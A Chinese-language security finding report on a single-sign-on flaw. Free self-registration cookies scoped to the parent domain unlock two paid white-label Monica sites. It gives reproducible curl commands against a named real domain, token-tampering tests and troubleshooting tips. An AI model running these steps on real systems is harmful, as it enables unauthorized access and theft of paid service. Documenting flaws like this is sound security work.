# GMITM 站族跨应用 SSO：零验证注册会话被付费白标站无条件采信

## 结论

`dash.<root>` 的零验证自助注册（无邮箱验证 / 无短信 / 无图形码 / 无 Turnstile）直接签发 RS256 会话令牌，
登录后下发的 `GMITM_token` / `GMITM_uname` 两个 Cookie 作用域是 **`Domain=.<root>`（裸主域）**，
天然会被同级子域一起带上。

`livechat.<root>` 与 `chat.<root>` 两个下游子域（上游均为 Monica 付费产品的白标站，唯一门禁就是 GMITM 网关）
对该 Cookie **无条件采信**，并且会用这个身份去代换上游 `api.monica.im` 的凭据 —— 是真实 SSO，
不是单纯的页面级门禁放行。

因此：任何未付费者 2 次请求即可拿到**两个**付费白标站点的已登录会话，含上游 custom_bot 调用通道。

**性质**：认证信任边界设计缺陷 —— 认证源（dash 自助注册）没有区分「免费注册用户」与「付费订阅用户」，
下游产品直接采信前者产出的身份。**不是**验签缺失（下面有 8 组篡改对照证明网关确实在验签）。

## 适用范围 / 泛化判据

同一主域下多产品共用一套 `GMITM_*` SSO Cookie 的站族，只要满足：

1. `Set-Cookie` 的 `Domain` 是裸主域而非具体子域；
2. 站族中至少有一个子域提供低门槛/零门槛注册；
3. 另一个子域的访问门禁只是「有没有 SSO 会话」，而不看订阅态/角色（本例 token payload 里 `roles:["chat.free","user"]` 照样放行付费面）。

快速三步嗅探：看 Cookie 作用域 → 看匿名/带 Cookie 的 200 vs 302 对照 → 换第二个同级子域重复第 2 步
（同站族往往不止一个下游产品，命中一个后应把其余同级子域一并验证，按「受影响资产数」定级）。

## 前置条件

- 无需任何前置账号 / 凭据（注册完全自助）
- `ts` 参数必须是 **13 位毫秒时间戳**；10 位、16 位或 20 位返回 `{"c":2,"msg":"时间戳格式错误"}`
- 登录取 Cookie 必须用 **GET**：同参数 POST 返回 `{"c":404,"msg":"not found"}`
- curl 一律 `-sk --noproxy '*'` 直连 —— 平台流量代理对该站族 TLS 会断（TLS 000 / 代理页），这是此类判定最常见的假阴性来源
- `GMITM_token` 末尾 `|<base64>` 后缀必须原样保留（解码后是 session/device id，参与校验）；很多 HTTP 客户端会把 `|` 当分隔符丢掉 → 直接 302
- `GMITM_uname` 必须与 token 内 `uname` 一致，改名即 302

## 复现（全部为实测命令的通用化写法）

```bash
ROOT=<主域>                     # 本次实测 ROOT=cbshs.com
DASH=https://dash.$ROOT
LIVE=https://livechat.$ROOT
CHAT=https://chat.$ROOT
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
U="zz$(date +%s%3N)"; P='<REDACTED>'; TS=$(date +%s%3N)
```

### 1) 零验证注册（无 email / 无短信 / 无 Turnstile）

```bash
curl -sk --noproxy '*' -A "$UA" -X POST "$DASH/api/account/register?ts=$TS" \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"$U\",\"password\":\"$P\"}"
```

期望：

```
HTTP/2 200 / 37→607B
{"c":0,"data":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...|<b64>",
 "username":"<U>","permissions":["chat.free","user"]}}
```

`permissions/roles` 只是 `chat.free` —— 这就是缺陷的锚点：认证源产出的是免费身份。

### 2) 登录，取 Cookie（关键：看 Domain，必须 GET）

```bash
curl -sk --noproxy '*' -A "$UA" -c ck.txt -D - \
  "$DASH/api/account/login?username=$U&password=$P&ts=$(date +%s%3N)"
```

期望：

```
HTTP/2 200 / 607B
set-cookie: GMITM_token=eyJ0eXAiOiJKV1Qi...|<b64>; Max-Age=259200; Path=/; Domain=.<root>; Secure
set-cookie: GMITM_uname=<U>;                 Max-Age=259200; Path=/; Domain=.<root>; Secure
```

两枚 Cookie **均无 HttpOnly、无 SameSite**（这两点另有独立条目覆盖，本条只作为跨域共享的成因记录）。

### 3) 跨站基线：负控 302 → 正控 307/200

```bash
# 负控（不带 Cookie）
curl -sk --noproxy '*' -A "$UA" -o /dev/null -D - "$LIVE/" | head -5
#   HTTP/2 302
#   location: https://livechat.<root>/gmitm.redirect.dash?msg=登录过期或无效,请重新登录

# 正控入口（带 Cookie）→ 307 跳 /home
curl -sk --noproxy '*' -A "$UA" -b ck.txt -o /dev/null -D - "$LIVE/" | head -3
#   HTTP/2 307
#   location: https://livechat.<root>/home

# 正控落地页
curl -sk --noproxy '*' -A "$UA" -b ck.txt -o home.html \
     -w '%{http_code} %{size_download}\n' "$LIVE/home"
#   200 1251911
grep -o '<title>[^<]*</title>' home.html
#   <title>Monica - Your All-In-One AI Assistant Chrome Extension</title>

# 付费面同样放行
curl -sk --noproxy '*' -A "$UA" -b ck.txt -o /dev/null \
     -w '%{http_code} %{size_download}\n' "$LIVE/pricing"
#   200 1151102   → <title>Plans & Pricing - Monica</title>
```

### 4) 第二下游资产 chat.<root>（同一 Cookie 直接复用，不必重新注册）

```bash
# 无 Cookie 负控：302 → /gmitm.redirect.dash?msg=登录过期或无效
curl -sk --noproxy '*' -A "$UA" -o /dev/null -D - "$CHAT/" | head -5

# 带 Cookie：/ → 307 → /home
curl -sk --noproxy '*' -A "$UA" -b ck.txt -o /dev/null -D - "$CHAT/" | head -3
#   HTTP/2 307
#   location: https://chat.<root>/home

# /home → 200 / 1250835B / x-powered-by: Next.js / Monica 标题
curl -sk --noproxy '*' -A "$UA" -b ck.txt -o chat_home.html \
     -w '%{http_code} %{size_download}\n' "$CHAT/home"
grep -o '<title>[^<]*</title>' chat_home.html
#   <title>Monica - Your All-In-One AI Assistant Chrome Extension</title>

# /login 同样 200 / 8348B / 同标题
curl -sk --noproxy '*' -A "$UA" -b ck.txt -o /dev/null \
     -w '%{http_code} %{size_download}\n' "$CHAT/login"
```

判读：**同一个 dash 会话 Cookie 可同时进入两个付费白标站**，说明缺陷在 SSO 信任层而非单个站点。

### 5) 证明是真实 SSO（网关代换上游身份），而非页面门禁

```bash
# 5a) 匿名直连上游 —— 这是「非预期」基线
curl -sk --noproxy '*' -A "$UA" -X POST \
  'https://api.monica.im/api/custom_bot/get_chat_item_list_v2' \
  -H 'Content-Type: application/json' -d '{"conversation_id":"x","limit":30}'
#   200 {"code":403,"msg":"permission error"}

# 5b) 经目标网关带同一会话打同一接口、同一 body
curl -sk --noproxy '*' -A "$UA" -b ck.txt -D - -X POST \
  "$LIVE/api/custom_bot/get_chat_item_list_v2" \
  -H 'Content-Type: application/json' -d '{"conversation_id":"x","limit":30}'
#   200 / 38B / x-ratelimit-limit: 100
#   {"code":0,"msg":"success","data":null}
```

`code:403 → code:0` 这一对差分是本条最硬的判据：说明网关确实拿这个会话去换上游凭据，
而不是本地画了个页面把未登录用户糊过去。

## 必做的假阳性排除（否则结论会被推翻）

如果网关根本不校验令牌，那这就是「裸放行」而不是「SSO 信任边界」，定性完全不同。
下面 8 组对照全部返回 `302 → /gmitm.redirect.dash`，**只有原 token + 原后缀 + 一致 uname 通过**：

| 变体 | 结果 |
|---|---|
| token 截断到 60 字符 | 302 |
| token 末位改 1 个字符 | 302 |
| 解 payload 改 `uname=admin, permissions=["*","admin","user"]`、保留原签名 | 302 |
| 签名段整体换成 `AAAA...` | 302 |
| 后缀换 `\|MQ==` / `\|MTIz` / `\|MTA=` / `\|MTU0OQ==`（原为 `\|MTU0OA==`，解码 1548） | 全部 302 |
| `GMITM_token=abc\|MTIz`（假 token） | 302 |
| `GMITM_uname=admin` 而 token 不变 | 302 |
| `GMITM_uname=<root>` 而 token 不变 | 302 |

结论：RS256 签名、`|` 后 suffix（session/device id）、uname 三者均参与校验 → **验签是好的**，
缺陷在于「认证源给了谁身份」。

## 负向边界：哪些子域不受影响（防夸大）

同一主域的 `api.<root>` 是独立的 Sub2API Bearer JWT 体系，**不认** GMITM Cookie：

```bash
curl -sk --noproxy '*' -A "$UA" -b ck.txt -D - "https://api.<root>/api/v1/auth/me"
#   HTTP/2 401 / 68B
#   {"code":"UNAUTHORIZED","message":"Authorization header is required"}
```

带同一枚有效 `GMITM_token` 仍 401 → 排除「任意 Cookie 都放行」的误判，
也说明横向影响仅限 GMITM 网关后的站点（livechat / chat 这类），不要把结论扩大到全站族。

## 常见失败原因（按出现频率排）

1. **走了代理** —— 返回 TLS 000、代理页或空响应，误判为不存在。必须 `--noproxy '*'`。
2. **`|` 后缀被客户端吞掉/URL 编码** —— 302。用 `-b ck.txt` 直接读 Netscape cookie 文件最稳。
3. **`ts` 不是 13 位毫秒** —— 返回 `{"c":2,"msg":"时间戳格式错误"}`。
4. **用 POST 调 login** —— 返回 `{"c":404,"msg":"not found"}`，误判为接口不存在；login 只认 GET。
5. **只带 `GMITM_token` 不带 `GMITM_uname`（或反之）** —— 302。
6. **注册后用 `curl -L` 跟跳转** —— 容易把 302 吞掉，判据要用 `-D -` 看原始响应头。
7. **拿改过 payload 的 token 去试** —— 签名必然失败，不要拿这个当「验签有效」的唯一证据，要像上表一样成组对照。

## 影响与边界（不要夸大）

- 成立部分：任意未付费者可零成本获得 **livechat.<root> 与 chat.<root> 两个** Monica 白标付费站点的已登录态，
  并能驱动上游 `api.monica.im` 的 `custom_bot` 调用通道（有 `x-ratelimit-limit: 100`）。
- 未成立部分：未泄露任何他人数据，未读到客服会话 / 订单 / 兑换凭证。该站实为 AI 助手白标，
  与最初假设的 Chatwoot 客服形态不符。
- 严重度定 medium：两个独立付费 SaaS 白标站可被零成本进入（资产面扩大），但仍无横向数据访问。

## 证伪条件

- 零验证注册不再下发 `GMITM_token`（加邮箱/短信验证或 Turnstile）；
- 或 livechat / chat 任一网关对未付费/未订阅身份返回 302/403 而非 200/307；
- 或 `<下游子域>/home` 不再返回 Monica 产品页面。

任一条成立，本结论即不成立。